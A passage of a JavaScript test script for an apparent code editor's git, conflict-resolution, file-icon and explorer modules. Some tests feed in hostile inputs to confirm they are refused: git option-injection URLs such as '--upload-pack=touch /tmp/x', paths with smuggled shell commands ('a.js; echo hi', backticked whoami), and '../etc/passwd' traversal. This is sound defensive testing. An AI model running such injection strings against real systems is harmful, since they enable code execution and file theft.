    if (typeof cur.ahead !== 'number' || typeof cur.behind !== 'number') throw new Error('ahead/behind missing')
    if (cur.ahead < 1) throw new Error(`expected local commits ahead of origin, got ${cur.ahead}`)

    // Git OPTION injection, not shell injection: a "URL" starting with a dash is read as a
    // flag, and --upload-pack turns a clone into code execution on this machine.
    for (const bad of ['--upload-pack=touch /tmp/x', '-u evil', 'javascript:x', '', 'ext::sh -c evil']) {
      if (ghMod.isSafeGitUrl(bad)) throw new Error(`accepted hostile URL: ${bad}`)
    }
    for (const good of ['ssh://git@box.internal/srv/atomic/git/x.git', 'git@box:x.git', 'https://h/x.git', '/srv/repos/x.git']) {
      if (!ghMod.isSafeGitUrl(good)) throw new Error(`rejected valid URL: ${good}`)
    }
    const clone = await ghMod.gitClone('--upload-pack=touch /tmp/x', WORKDIR)
    if (clone.ok) throw new Error('cloned a flag-shaped URL')
    return `main is ${cur.ahead} ahead; 5 hostile URLs refused, 4 valid accepted`
  })

  await step('conflicts.ts: diff3 base section is parsed and never survives a resolve', async () => {
    const diff3 = 'a\n<<<<<<< HEAD\nours\n||||||| base\nancestor\n=======\ntheirs\n>>>>>>> topic\nz\n'
    const [h] = conflicts.parseConflicts(diff3)
    if (!h) throw new Error('diff3 hunk not parsed')
    if (h.baseStart === undefined) throw new Error('base section not detected - it would survive into the file')
    for (const choice of ['current', 'incoming', 'both']) {
      const out = conflicts.resolveHunk(diff3, h, choice)
      if (conflicts.hasConflictMarkers(out)) throw new Error(`markers survived a '${choice}' resolve`)
      if (out.includes('ancestor')) throw new Error(`diff3 ancestor text survived a '${choice}' resolve`)
    }
    // A stray marker is not a parseable hunk, but must still block a commit.
    if (conflicts.parseConflicts('x\n=======\ny\n').length !== 0) throw new Error('invented a hunk from a stray marker')
    if (!conflicts.hasConflictMarkers('x\n=======\ny\n')) throw new Error('stray marker would reach a commit')
    // An unterminated conflict must not yield a hunk with a guessed end.
    if (conflicts.parseConflicts('<<<<<<< HEAD\nours\n').length !== 0) throw new Error('guessed an end for an unterminated conflict')
    return 'diff3 base dropped on all 3 choices; stray + unterminated markers handled'
  })

  await step('git hotspots: aggregates commits + churn per file over history', async () => {
    // Make readme.md the hottest file with two more commits (3 total).
    const { execSync: x } = require('node:child_process')
    fs.writeFileSync(path.join(REPO_DIR, 'readme.md'), 'hello\nworld\n')
    x(`git -C "${REPO_DIR}" commit -qam edit1`, { shell: '/bin/bash' })
    fs.writeFileSync(path.join(REPO_DIR, 'readme.md'), 'hello\nworld\nagain\n')
    x(`git -C "${REPO_DIR}" commit -qam edit2`, { shell: '/bin/bash' })
    // A rename must NOT create a phantom "{old => new}" hotspot (--no-renames).
    const { execSync: xr } = require('node:child_process')
    fs.writeFileSync(path.join(REPO_DIR, 'oldname.js'), 'module.exports = 0\n')
    xr(`git -C "${REPO_DIR}" add -A && git -C "${REPO_DIR}" commit -qm addold`, { shell: '/bin/bash' })
    xr(`git -C "${REPO_DIR}" mv oldname.js newname.js && git -C "${REPO_DIR}" commit -qm rename`, { shell: '/bin/bash' })
    const hot = await ghMod.gitHotspots(REPO_DIR)
    if (!Array.isArray(hot) || hot.length === 0) throw new Error(`no hotspots: ${JSON.stringify(hot)}`)
    const readme = hot.find((h) => h.file === 'readme.md')
    if (!readme || readme.commits < 3) throw new Error(`readme not hottest: ${JSON.stringify(hot)}`)
    if (typeof readme.churn !== 'number' || readme.churn <= 0) throw new Error('churn not counted')
    if (hot[0].file !== 'readme.md') throw new Error(`expected readme.md #1, got ${hot[0].file}`)
    if (hot.some((h) => /=>|[{}]/.test(h.file))) throw new Error(`phantom rename path in hotspots: ${JSON.stringify(hot.map((h) => h.file))}`)
    if (!hot.some((h) => h.file === 'newname.js')) throw new Error('renamed-to file not counted as its own path')
    // Opening a SUBFOLDER of a repo must yield PROJECT-relative paths scoped to that folder — the same
    // namespace as the index/debt/architecture folds. Repo-root-relative paths here silently empty the
    // Fragile watchlist (nothing joins) and it falsely reads "your busiest files look clean".
    const sub = path.join(REPO_DIR, 'hotpkg') // own folder: the authorship test below owns `pkg/`
    fs.mkdirSync(sub, { recursive: true })
    fs.writeFileSync(path.join(sub, 'deep.js'), 'module.exports = 1\n')
    xr(`git -C "${REPO_DIR}" add -A && git -C "${REPO_DIR}" commit -qm deep`, { shell: '/bin/bash' })
    const subHot = await ghMod.gitHotspots(sub)
    if (!subHot.some((h) => h.file === 'deep.js')) throw new Error(`subfolder hotspots must be project-relative ("deep.js", not "pkg/app/deep.js"): ${JSON.stringify(subHot.map((h) => h.file))}`)
    if (subHot.some((h) => h.file === 'readme.md')) throw new Error('subfolder hotspots must be scoped to that folder, not the whole repo')
    // A dir outside any git repo returns [] and never throws (os.tmpdir is not a repo).
    const nonRepo = fs.mkdtempSync(path.join(require('node:os').tmpdir(), 'atomic-nonrepo-'))
    try {
      const none = await ghMod.gitHotspots(nonRepo)
      if (!Array.isArray(none) || none.length) throw new Error('non-repo path should give []')
    } finally {
      fs.rmSync(nonRepo, { recursive: true, force: true })
    }
    return `readme.md hottest: ${readme.commits} commits, churn ${readme.churn}`
  })

  await step('Work-Safety: workSafety fold + gitWorkingStat + gitShowHead/restore reversibility', async () => {
    const ws = require(path.join(WORKDIR, 'shared', 'worksafety.js'))
    const undoMod = require(path.join(WORKDIR, 'main', 'undo.js'))
    const os = require('node:os')
    const { execSync: x } = require('node:child_process')
    // --- F1: workSafety() PURE fold (hand-built inputs, no I/O) ---
    const NOW = 1_700_000_000_000
    const dirty = ws.workSafety({ isRepo: true, isRepoRoot: true, changedFiles: 3, lastCommitTs: NOW - 3 * 86400_000, sessionEdits: 5, restorePoints: 2, now: NOW })
    if (dirty.band !== 'amber' || !/3 changed files/.test(dirty.verdict)) throw new Error('uncommitted changes → amber + count: ' + JSON.stringify(dirty))
    if (!dirty.canBackup) throw new Error('a repo ROOT with changes must offer Back up now')
    if (!dirty.lines.some((l) => /3 days ago/.test(l)) || !dirty.lines.some((l) => /5 AI edits and 2 restore points/.test(l))) throw new Error('lines must name last-backup age + session-only counts: ' + JSON.stringify(dirty.lines))
    const clean = ws.workSafety({ isRepo: true, isRepoRoot: true, changedFiles: 0, lastCommitTs: NOW - 1000, sessionEdits: 0, restorePoints: 0, now: NOW })
    if (clean.band !== 'green' || clean.canBackup) throw new Error('clean repo → green, no backup button: ' + JSON.stringify(clean))
    // Review fix: a SUBFOLDER of a bigger repo must NOT offer one-click backup (would commit the parent) — warn instead.
    const sub = ws.workSafety({ isRepo: true, isRepoRoot: false, changedFiles: 2, lastCommitTs: NOW - 1000, sessionEdits: 0, restorePoints: 0, now: NOW })
    if (sub.canBackup) throw new Error('a subfolder project must NOT offer one-click Back up now')
    if (!sub.lines.some((l) => /inside a bigger project/i.test(l))) throw new Error('a subfolder must explain why backup is not offered: ' + JSON.stringify(sub.lines))
    // Review fix: a non-git project is AMBER (a nudge), never RED — the files persist on disk; only undo is session-only.
    const noRepoRisk = ws.workSafety({ isRepo: false, isRepoRoot: false, changedFiles: 0, lastCommitTs: 0, sessionEdits: 4, restorePoints: 0, now: NOW })
    if (noRepoRisk.band !== 'amber' || noRepoRisk.canBackup) throw new Error('non-repo (even with session edits) → amber, no backup: ' + JSON.stringify(noRepoRisk))
    if (ws.workSafety({ isRepo: false, isRepoRoot: false, changedFiles: 0, lastCommitTs: 0, sessionEdits: 0, restorePoints: 0, now: NOW }).band !== 'amber') throw new Error('non-repo, no work → amber')
    // formatChangedFiles sentences (names only).
    if (ws.formatChangedFiles({ file: 'a.js', kind: 'modified', added: 4, removed: 1 }) !== 'Modified: a.js (+4 / −1)') throw new Error('modified sentence wrong')
    if (ws.formatChangedFiles({ file: 'b.js', kind: 'new', added: 9, removed: 0 }) !== 'Brand-new: b.js (+9)') throw new Error('new sentence wrong')
    if (ws.formatChangedFiles({ file: 'c.js', kind: 'deleted', added: 0, removed: 7 }) !== 'Deleted: c.js') throw new Error('deleted sentence wrong')
    // --- F2/F3: against a fresh isolated temp git repo (project = repo root) ---
    const wdir = fs.mkdtempSync(path.join(os.tmpdir(), 'atomic-ws-'))
    try {
      x(`git -C "${wdir}" init -q && git -C "${wdir}" config user.email t@t && git -C "${wdir}" config user.name T`, { shell: '/bin/bash' })
      fs.writeFileSync(path.join(wdir, 'a.js'), 'line1\nline2\n')
      fs.writeFileSync(path.join(wdir, 'del.js'), 'to be deleted\n')
      fs.writeFileSync(path.join(wdir, 'logo.bin'), Buffer.from([0, 1, 2, 255, 254]))
      fs.writeFileSync(path.join(wdir, 'rn.js'), 'renamed\n')
      x(`git -C "${wdir}" add -A && git -C "${wdir}" commit -qm init`, { shell: '/bin/bash' })
      // Working changes: modify a.js, add untracked new.txt, delete a text + a BINARY file, rename rn.js.
      fs.writeFileSync(path.join(wdir, 'a.js'), 'line1\nline2\nline3\nline4\n')
      fs.writeFileSync(path.join(wdir, 'new.txt'), 'brand new\n')
      fs.rmSync(path.join(wdir, 'del.js'), { force: true })
      fs.rmSync(path.join(wdir, 'logo.bin'), { force: true })
      x(`git -C "${wdir}" mv rn.js rn2.js`, { shell: '/bin/bash' })
      const statList = await ghMod.gitWorkingStat(wdir)
      // Wave 22: gitWorkingStat now returns {files,total,capped,exact} so the count can be honest.
      const stat = statList.files
      if (statList.total !== stat.length || statList.capped) throw new Error('a small tree must report an exact, uncapped total: ' + JSON.stringify({ total: statList.total, capped: statList.capped }))
      if (!statList.exact) throw new Error('a small tree is never truncated, so exact must be true')
      const byf = (f) => stat.find((s) => s.file === f)
      if (!byf('a.js') || byf('a.js').kind !== 'modified' || byf('a.js').added < 1) throw new Error('modified file must have numeric adds: ' + JSON.stringify(byf('a.js')))
      if (!byf('new.txt') || byf('new.txt').kind !== 'new') throw new Error('untracked file must be Brand-new (never dropped)')
      if (!byf('del.js') || byf('del.js').kind !== 'deleted') throw new Error('a deleted text file must be labelled deleted: ' + JSON.stringify(byf('del.js')))
      // Review fix: a DELETED BINARY (numstat "-\t-") must still be "deleted", not mislabelled "modified".
      if (!byf('logo.bin') || byf('logo.bin').kind !== 'deleted') throw new Error('a deleted BINARY must be labelled deleted (name-status D), not modified: ' + JSON.stringify(byf('logo.bin')))
      // Review fix: a rename with --no-renames splits into deleted old + new — NEVER a phantom "{old => new}".
      if (stat.some((s) => /=>|[{}]/.test(s.file))) throw new Error('phantom rename path leaked into gitWorkingStat: ' + JSON.stringify(stat.map((s) => s.file)))
      if (!byf('rn.js') || byf('rn.js').kind !== 'deleted' || !byf('rn2.js')) throw new Error('a rename must show the old path deleted + the new path present: ' + JSON.stringify(stat))
      // gitShowHead returns the COMMITTED content; a not-yet-committed path → null; unsafe paths → null.
      const committed = await ghMod.gitShowHead(wdir, 'a.js')
      if (committed !== 'line1\nline2\n') throw new Error('gitShowHead must return the committed blob: ' + JSON.stringify(committed))
      if ((await ghMod.gitShowHead(wdir, 'new.txt')) !== null) throw new Error('a not-yet-committed file → null (nothing to restore to)')
      for (const bad of ['../etc/passwd', 'a.js; echo hi', 'a.js`whoami`', '/abs/path']) if ((await ghMod.gitShowHead(wdir, bad)) !== null) throw new Error('unsafe path must be rejected: ' + bad)
      // Restore composition = snapshot(current) then write(committed); undo() brings the current back (reversible).
      const absA = path.join(wdir, 'a.js')
      undoMod.snapshot(absA, 'restore a.js')
      fs.writeFileSync(absA, committed)
      if (fs.readFileSync(absA, 'utf8') !== 'line1\nline2\n') throw new Error('restore must write the committed content')
      undoMod.undo()
      if (fs.readFileSync(absA, 'utf8') !== 'line1\nline2\nline3\nline4\n') throw new Error('restore must be reversible via undo')
    } finally {
      fs.rmSync(wdir, { recursive: true, force: true })
    }
    // --- Review fix: SUBFOLDER of a repo → project-relative paths + gitShowHead resolves the subfolder's own file ---
    const sup = fs.mkdtempSync(path.join(os.tmpdir(), 'atomic-ws-mono-'))
    try {
      fs.mkdirSync(path.join(sup, 'proj', 'src'), { recursive: true })
      x(`git -C "${sup}" init -q && git -C "${sup}" config user.email t@t && git -C "${sup}" config user.name T`, { shell: '/bin/bash' })
      fs.writeFileSync(path.join(sup, 'sibling.js'), 'unrelated\n') // a sibling OUTSIDE the project
      fs.writeFileSync(path.join(sup, 'proj', 'src', 'f.js'), 'orig\n')
      x(`git -C "${sup}" add -A && git -C "${sup}" commit -qm init`, { shell: '/bin/bash' })
      const proj = path.join(sup, 'proj')
      fs.writeFileSync(path.join(proj, 'src', 'f.js'), 'orig\nchanged\n')
      fs.writeFileSync(path.join(sup, 'sibling.js'), 'unrelated\nEDITED\n') // dirty sibling must NOT appear
      const sstat = (await ghMod.gitWorkingStat(proj)).files
      if (!sstat.some((s) => s.file === 'src/f.js')) throw new Error('subfolder paths must be PROJECT-relative (src/f.js), got: ' + JSON.stringify(sstat.map((s) => s.file)))
      if (sstat.some((s) => /sibling\.js/.test(s.file))) throw new Error('a dirty SIBLING outside the project must NOT be listed: ' + JSON.stringify(sstat.map((s) => s.file)))
      // gitShowHead with the project-relative path returns the subfolder file's committed content (not a doubled path).
      if ((await ghMod.gitShowHead(proj, 'src/f.js')) !== 'orig\n') throw new Error('gitShowHead must resolve the subfolder file via HEAD:./: ' + JSON.stringify(await ghMod.gitShowHead(proj, 'src/f.js')))
      // gitInfo reports the subfolder as NOT the repo root.
      const info = await ghMod.gitInfo(proj)
      if (!info.isRepo || info.isRepoRoot) throw new Error('a subfolder must be isRepo=true, isRepoRoot=false: ' + JSON.stringify({ isRepo: info.isRepo, isRepoRoot: info.isRepoRoot }))
    } finally {
      fs.rmSync(sup, { recursive: true, force: true })
    }
    // non-repo → [] (never throws).
    const nonRepo = fs.mkdtempSync(path.join(os.tmpdir(), 'atomic-ws-nonrepo-'))
    try {
      const nonRepoStat = await ghMod.gitWorkingStat(nonRepo)
      if (nonRepoStat.files.length || nonRepoStat.total !== 0) throw new Error('non-repo gitWorkingStat must be empty')
      if (!nonRepoStat.exact) throw new Error('an empty non-repo list is honestly EXACT — there is nothing to miscount')
    } finally {
      fs.rmSync(nonRepo, { recursive: true, force: true })
    }
    return 'workSafety bands/subfolder-warn/non-repo-amber; gitWorkingStat modified/new/deleted/binary-deleted/rename(no-phantom); subfolder project-relative + no sibling; gitShowHead safe; restore reversible'
  })

  await step('git authorship: per-file owners by commit count; non-repo → []; no rename phantom', async () => {
    // REPO_DIR by now: readme.md has init + edit1 + edit2 (3 commits), all author "T";
    // plus oldname.js → newname.js rename from the hotspots test.
    // Add one ALIAS commit — same email t@t, different name "Theodore" — which must
    // DEDUP into the single "T" owner (email-based identity), not a second author.
    fs.writeFileSync(path.join(REPO_DIR, 'readme.md'), 'hello\nworld\nagain\nalias\n')
    require('node:child_process').execSync(`git -C "${REPO_DIR}" -c user.name=Theodore -c user.email=t@t commit -qam alias`, { shell: '/bin/bash' })
    const own = await ghMod.gitAuthorship(REPO_DIR)
    if (!Array.isArray(own) || own.length === 0) throw new Error('no authorship: ' + JSON.stringify(own))
    const readme = own.find((o) => o.file === 'readme.md')
    if (!readme || readme.authors[0].name !== 'T' || readme.authors[0].commits < 4) throw new Error('readme owner wrong: ' + JSON.stringify(readme))
    if (readme.authors.length !== 1) throw new Error('name aliases under one email were not deduped: ' + JSON.stringify(readme.authors))
    if (readme.authors[0].email !== 't@t') throw new Error('canonical email missing: ' + JSON.stringify(readme.authors[0]))
    if (own.some((o) => /=>|[{}]/.test(o.file))) throw new Error('phantom rename path in authorship: ' + JSON.stringify(own.map((o) => o.file)))
    if (!own.some((o) => o.file === 'newname.js')) throw new Error('renamed-to file not counted under its own path')
    // rollupOwners folds files → directory owners (pure), deduped by EMAIL.
    const roll = ghMod.rollupOwners(own)
    const rootDir = roll.find((m) => m.dir === '.')
    if (!rootDir || rootDir.owners[0].name !== 'T') throw new Error('rollup owner wrong: ' + JSON.stringify(roll))
    if (rootDir.owners.filter((o) => o.email === 't@t').length !== 1) throw new Error('rollup did not dedup one identity across files: ' + JSON.stringify(rootDir.owners))
    // Same NAME, DIFFERENT email = two DIFFERENT people → stay two owners (identity = email).
    fs.writeFileSync(path.join(REPO_DIR, 'shared.js'), 'module.exports = 1\n')
    const xc = require('node:child_process').execSync
    xc(`git -C "${REPO_DIR}" add -A && git -C "${REPO_DIR}" -c user.name=Sam -c user.email=sam@a commit -qm s1`, { shell: '/bin/bash' })
    fs.writeFileSync(path.join(REPO_DIR, 'shared.js'), 'module.exports = 2\n')
    xc(`git -C "${REPO_DIR}" -c user.name=Sam -c user.email=sam@b commit -qam s2`, { shell: '/bin/bash' })
    const shared = (await ghMod.gitAuthorship(REPO_DIR)).find((o) => o.file === 'shared.js')
    if (!shared || shared.authors.length !== 2) throw new Error('same name / different email must stay two owners: ' + JSON.stringify(shared))
    // Scoping: authorship for a SUBFOLDER of a repo returns only that folder's
    // files, PROJECT-relative (no repo-root files, no path prefix).
    const sub = path.join(REPO_DIR, 'pkg')
    fs.mkdirSync(sub, { recursive: true })
    fs.writeFileSync(path.join(sub, 'inner.js'), 'module.exports = 1\n')
    require('node:child_process').execSync(`git -C "${REPO_DIR}" add -A && git -C "${REPO_DIR}" commit -qm addpkg`, { shell: '/bin/bash' })
    const subOwn = await ghMod.gitAuthorship(sub)
    if (!subOwn.some((o) => o.file === 'inner.js')) throw new Error('subfolder file not project-relative: ' + JSON.stringify(subOwn.map((o) => o.file)))
    if (subOwn.some((o) => o.file === 'readme.md' || o.file.includes('/'))) throw new Error('subfolder authorship leaked repo-root files: ' + JSON.stringify(subOwn.map((o) => o.file)))
    // A dir outside any git repo → [] and never throws.
    const nonRepo = fs.mkdtempSync(path.join(require('node:os').tmpdir(), 'atomic-noauthor-'))
    try {
      if ((await ghMod.gitAuthorship(nonRepo)).length) throw new Error('non-repo should give []')
    } finally {
      fs.rmSync(nonRepo, { recursive: true, force: true })
    }
    return `readme owner T; subfolder scoped+relativized; rollup ok; non-repo → []`
  })

  await step('crossRepoGraph: owners merged by lowercased email across repos; hotspots repo-qualified; junk skipped', async () => {
    const x = require('node:child_process').execSync
    const r1 = path.join(WORKDIR, 'cr-repo1')
    const r2 = path.join(WORKDIR, 'cr-repo2')
    const r3 = path.join(WORKDIR, 'dup', 'cr-repo1') // SAME basename as r1, different repo
    for (const [dir, email] of [[r1, 'Sam@Example.com'], [r2, 'sam@example.com'], [r3, 'SAM@example.com']]) {
      fs.mkdirSync(path.join(dir, 'src'), { recursive: true })
      x(`git init -q -b main "${dir}"`, { shell: '/bin/bash' })
      fs.writeFileSync(path.join(dir, 'src', 'app.js'), 'module.exports = 1\n') // colliding dir 'src' + file across repos
      x(`git -C "${dir}" add -A && git -C "${dir}" -c user.name=Sam -c user.email=${email} commit -qm c1`, { shell: '/bin/bash' })
    }
    const notgit = fs.mkdtempSync(path.join(require('node:os').tmpdir(), 'cr-notgit-')) // truly outside any repo
    try {
      // Includes a subfolder of r1 (→ dedupes to r1 by git toplevel), a non-git dir, a missing
      // path, and an exact DUPLICATE — those collapse/skip; r3 shares r1's basename but is a
      // DISTINCT repo → 3 aggregate, with the colliding display name disambiguated.
      const graph = await ghMod.crossRepoGraph([r1, r2, r3, path.join(r1, 'src'), notgit, path.join(WORKDIR, 'cr-missing'), r1])
      if (graph.repos.length !== 3) throw new Error('expected 3 aggregated repos (subfolder/dup/non-git/missing skipped, r3 distinct): ' + JSON.stringify(graph.repos))
      if (new Set(graph.repos).size !== 3) throw new Error('same-basename repos must get distinct display names: ' + JSON.stringify(graph.repos))
      if (graph.owners.length !== 1) throw new Error('same person (diff-case email) must merge to ONE owner: ' + JSON.stringify(graph.owners))
      const sam = graph.owners[0]
      if ((sam.email || '').toLowerCase() !== 'sam@example.com' || sam.repos !== 3) throw new Error('Sam should span 3 DISTINCT repos (counted by root, not basename): ' + JSON.stringify(sam))
      if (sam.commits < 3) throw new Error('cross-repo commit weight not summed: ' + JSON.stringify(sam))
      // The identically-named src/app.js in each repo must be REPO-QUALIFIED (3 distinct hotspots).
      const spots = graph.hotspots.filter((h) => /\/src\/app\.js$/.test(h.file))
      if (spots.length !== 3 || new Set(spots.map((h) => h.file)).size !== 3) throw new Error('hotspots not repo-qualified (collision): ' + JSON.stringify(graph.hotspots.map((h) => h.file)))
    } finally {
      fs.rmSync(notgit, { recursive: true, force: true })
    }
    return 'owners merged by lowercased email across 3 repos (same-basename distinct); src/app.js repo-qualified; dup/non-git/missing skipped'
  })

  // ---------- Explorer: file-icon theme + normalised tree model (2026-09-02) ----------
  const fileIcons = require(path.join(WORKDIR, 'shared', 'file-icons.js'))
  const explorer = require(path.join(WORKDIR, 'explorer', 'model.js'))
  const setiTheme = JSON.parse(
    fs.readFileSync(path.join(SRC, 'renderer', 'src', 'assets', 'file-icons', 'seti', 'vs-seti-icon-theme.json'), 'utf8')
  )

  await step('file icons: VS Code matching order — name, multi-dot extension, extension, language, default', () => {
    const { resolveIconId, extensionCandidates, languageIdFor, decodeFontCharacter } = fileIcons
    // Longest-first extension candidates; a dotfile's whole tail is its extension.
    if (extensionCandidates('app.spec.ts').join('|') !== 'spec.ts|ts') throw new Error('multi-dot order: ' + extensionCandidates('app.spec.ts'))
    if (extensionCandidates('.gitignore').join('|') !== 'gitignore') throw new Error('dotfile extension: ' + extensionCandidates('.gitignore'))
    if (extensionCandidates('noext').length !== 0) throw new Error('a name with no dot has no extension')
    if (extensionCandidates('trailing.').length !== 0) throw new Error('a trailing dot is not an extension')

    // A hand-built theme proves the ORDER, independent of what Seti happens to contain.
    const theme = {
      iconDefinitions: { name: {}, qualified: {}, multi: {}, simple: {}, lang: {}, def: {}, folder: {}, folderOpen: {} },
      file: 'def',
      folder: 'folder',
      folderExpanded: 'folderOpen',
      fileNames: { 'index.ts': 'name', 'src/index.ts': 'qualified' },
      fileExtensions: { 'spec.ts': 'multi', ts: 'simple' },
      languageIds: { typescript: 'lang' }
    }
    if (resolveIconId(theme, { name: 'index.ts', parentName: 'src' }) !== 'qualified') throw new Error('parent-qualified filename must win')
    if (resolveIconId(theme, { name: 'index.ts', parentName: 'lib' }) !== 'name') throw new Error('exact filename')
    if (resolveIconId(theme, { name: 'a.spec.ts' }) !== 'multi') throw new Error('multi-dot extension')
    if (resolveIconId(theme, { name: 'a.ts' }) !== 'simple') throw new Error('simple extension')
    if (resolveIconId(theme, { name: 'a.mts' }) !== 'lang') throw new Error('language fallback (mts -> typescript)')
    if (resolveIconId(theme, { name: 'a.unknownzz' }) !== 'def') throw new Error('default fallback')
    // Case-insensitive on every path.
    if (resolveIconId(theme, { name: 'INDEX.TS' }) !== 'name') throw new Error('filename match must be case-insensitive')
    if (resolveIconId(theme, { name: 'A.SPEC.TS' }) !== 'multi') throw new Error('extension match must be case-insensitive')
    if (resolveIconId(theme, { name: 'Index.ts', parentName: 'SRC' }) !== 'qualified') throw new Error('parent match must be case-insensitive')
    // Folders, expanded and not; and a theme with NO folder icon returns null rather than a file icon.
    if (resolveIconId(theme, { name: 'src', isDir: true }) !== 'folder') throw new Error('folder icon')
    if (resolveIconId(theme, { name: 'src', isDir: true, expanded: true }) !== 'folderOpen') throw new Error('expanded folder icon')
    if (resolveIconId({ iconDefinitions: {}, file: 'def' }, { name: 'src', isDir: true }) !== null) throw new Error('a theme with no folder icon must yield null, not the file icon')
    // Light variant overrides only what it declares.
    const dual = { ...theme, light: { fileExtensions: { ts: 'lightSimple' } }, iconDefinitions: { ...theme.iconDefinitions, lightSimple: {} } }
    if (resolveIconId(dual, { name: 'a.ts' }, 'light') !== 'lightSimple') throw new Error('light override')
    if (resolveIconId(dual, { name: 'index.ts' }, 'light') !== 'name') throw new Error('light must fall through to the base for keys it does not declare')

    if (languageIdFor('Dockerfile') !== 'dockerfile' || languageIdFor('docker-compose.yml') !== 'dockercompose') throw new Error('filename languages')
    if (languageIdFor('.env.local') !== 'dotenv') throw new Error('prefix language (.env.local)')
    // The theme writes the escape as text: the JS literal below is a backslash followed by E001,
    // which must decode to the actual PUA character the font draws.
    if (decodeFontCharacter('\\E001') !== '') throw new Error('font character decode')
    if (decodeFontCharacter('\\e001') !== '') throw new Error('lower-case hex escape')
    if (decodeFontCharacter(undefined) !== null) throw new Error('missing font character')
    return 'qualified > name > multi-dot > extension > language > default; case-insensitive; light layering; null for a folder-less theme'
  })

  await step('file icons: the bundled Seti theme resolves the everyday types to their real glyphs', () => {
    const { resolveFileIcon } = fileIcons
    const id = (n) => (resolveFileIcon(setiTheme, { name: n }) || {}).id
    const expect = {
      'app.js': '_javascript', 'app.mjs': '_javascript', 'app.cjs': '_javascript',
      'main.ts': '_typescript', 'App.tsx': '_react', 'App.jsx': '_react', 'types.d.ts': '_typescript',
      'a.spec.js': '_javascript_1', 'a.test.ts': '_typescript_1',
      'package.json': '_json', 'tsconfig.json': '_tsconfig', 'vite.config.ts': '_vite', 'webpack.config.js': '_webpack',
      '.gitignore': '_git', '.npmrc': '_npm_1', 'Dockerfile': '_docker', 'docker-compose.yml': '_docker_3',
      'App.vue': '_vue', 'App.svelte': '_svelte', 'main.py': '_python', 'main.go': '_go2', 'main.rs': '_rust',
      'Main.java': '_java', 'README.md': '_info', 'notes.md': '_markdown', 'style.css': '_css',
      'index.html': '_html_3', 'conf.yaml': '_yml', 'x.toml': '_config', 'logo.png': '_image', 'a.zip': '_zip_1', '.env': '_config'
    }
    for (const [name, want] of Object.entries(expect)) {
      const got = id(name)
      if (got !== want) throw new Error(`${name}: expected ${want}, got ${got}`)
    }
    // A JavaScript file must be the theme's OWN javascript glyph and colour, not a generic page.
    const js = resolveFileIcon(setiTheme, { name: 'server.js' })
    if (js.color !== '#cbcb41' || !js.char) throw new Error('javascript glyph/colour: ' + JSON.stringify(js))
    if (resolveFileIcon(setiTheme, { name: 'x.unknownzz' }).id !== '_default') throw new Error('unknown extension falls back to the default file icon')
    // Seti genuinely has no folder icons — VS Code draws only the twisty, and so must we.
    if (resolveFileIcon(setiTheme, { name: 'src', isDir: true }) !== null) throw new Error('Seti must yield no folder icon')
    return `${Object.keys(expect).length} everyday types map to their real Seti glyphs; JS is #cbcb41`
  })

  await step('file icons: an imported theme is DATA — traversal, URLs and executable keys are refused', () => {
    const { validateIconTheme } = fileIcons
    const ok = validateIconTheme({ iconDefinitions: { a: { iconPath: 'icons/a.svg' } }, fonts: [{ src: [{ path: './f.woff', format: 'woff' }] }] })
    if (!ok.ok || ok.assets.length !== 2) throw new Error('a well-formed theme must pass: ' + JSON.stringify(ok))
    const bad = [
      [{ iconDefinitions: { a: { iconPath: '../../etc/passwd.svg' } } }, 'traversal'],
      [{ iconDefinitions: { a: { iconPath: '/etc/passwd.svg' } } }, 'absolute path'],
      [{ iconDefinitions: { a: { iconPath: 'https://evil.example/a.svg' } } }, 'remote URL'],
      [{ iconDefinitions: { a: { iconPath: 'data:image/svg+xml;base64,AAA' } } }, 'data URL'],
      [{ iconDefinitions: { a: { iconPath: 'a.exe' } } }, 'non-asset extension'],
      [{ iconDefinitions: { a: {} }, main: './extension.js' }, 'executable entry point'],
      [{ iconDefinitions: { a: {} }, contributes: {} }, 'contribution point'],
      [{ iconDefinitions: { a: {} }, activationEvents: ['*'] }, 'activation events'],
      [{ iconDefinitions: { a: { fontCharacter: 42 } } }, 'non-string fontCharacter'],
      [{ nope: 1 }, 'no iconDefinitions'],
      ['not an object', 'not an object'],
      [{ iconDefinitions: { a: {} }, fonts: [{ src: [{ path: '../x.woff' }] }] }, 'font traversal']
    ]
    for (const [theme, why] of bad) {
      const res = validateIconTheme(theme)
      if (res.ok) throw new Error(`accepted a theme it should refuse (${why})`)
      if (!res.error) throw new Error(`refused "${why}" with no reason`)
    }
    if (validateIconTheme({ iconDefinitions: { a: { iconPath: 'a.svg' } } }, 0).ok) throw new Error('asset-count limit not enforced')
    return `${bad.length} malformed/hostile themes refused with a reason each; a valid one passes with its assets listed`
  })

  await step('explorer model: flatten, compact folders, sorting, and lazy depth', () => {
    const { flatten, sortEntries } = explorer
    const d = (path, isDir, extra) => Object.assign({ name: path.split('/').pop(), path, isDir }, extra || {})
    // Folders first, then case-insensitive natural order.
    const sorted = sortEntries([d('b.ts', false), d('A', true), d('a.ts', false), d('file10', false), d('file2', false), d('B', true)]).map((e) => e.name)
    if (sorted.join('|') !== 'A|B|a.ts|b.ts|file2|file10') throw new Error('sort: ' + sorted.join('|'))
    if (sortEntries([d('B', true), d('a.ts', false)], 'name').map((e) => e.name).join('|') !== 'a.ts|B') throw new Error('sort=name must not group folders first')

    // Only EXPANDED, LOADED folders contribute rows: this is what makes the cost proportional to
    // what is on screen rather than to the repository.
    const children = new Map([
      ['', [d('src', true), d('readme.md', false)]],
      ['src', [d('src/app.ts', false)]]
    ])
    let rows = flatten({ children, expanded: new Set(), loading: new Set() })
    if (rows.map((r) => r.label).join('|') !== 'src|readme.md') throw new Error('collapsed tree must show only the root: ' + rows.map((r) => r.label))
    rows = flatten({ children, expanded: new Set(['src']), loading: new Set() })
    if (rows.map((r) => r.label).join('|') !== 'src|app.ts|readme.md') throw new Error('expanded: ' + rows.map((r) => r.label))
    if (rows[1].depth !== 1 || rows[1].parentName !== 'src') throw new Error('child depth/parentName: ' + JSON.stringify(rows[1]))

    // Compact folders: a single-child chain of folders becomes ONE row whose path is the tail.
    const chain = new Map([
      ['', [d('com', true)]],
      ['com', [d('com/example', true)]],
      ['com/example', [d('com/example/app', true)]],
      ['com/example/app', [d('com/example/app/Main.java', false)]]
    ])
    const exp = new Set(['com', 'com/example', 'com/example/app'])
    const compact = flatten({ children: chain, expanded: exp, loading: new Set() })
    if (compact[0].label !== 'com/example/app' || compact[0].path !== 'com/example/app') throw new Error('compact chain: ' + JSON.stringify(compact[0]))
    if (compact[0].segments.length !== 3) throw new Error('each segment must stay clickable')
    if (compact[1].label !== 'Main.java' || compact[1].depth !== 1) throw new Error('chain child depth')
